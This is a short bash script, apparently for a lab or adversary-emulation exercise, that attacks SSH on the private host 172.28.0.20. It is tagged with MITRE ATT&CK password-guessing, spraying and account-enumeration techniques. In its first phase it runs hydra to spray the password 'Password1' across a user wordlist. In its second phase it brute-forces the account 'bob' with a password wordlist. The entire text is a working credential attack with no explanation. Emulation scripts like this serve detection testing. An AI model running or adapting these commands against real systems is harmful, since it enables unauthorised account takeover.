#!/bin/bash
# MITRE T1110.001 Password Guessing / T1110.003 Password Spraying / T1087 user enumeration
T=172.28.0.20
echo "[*] Phase 1: username enumeration / spraying common accounts"
hydra -L /wordlists/users.txt -p 'Password1' -t 4 -I ssh://$T 2>&1 | grep -E 'login:|valid|attempt' 
echo "[*] Phase 2: password brute force against user bob"
hydra -l bob -P /wordlists/passwords.txt -t 4 -I -f ssh://$T 2>&1 | grep -E 'login:|valid|attempt'
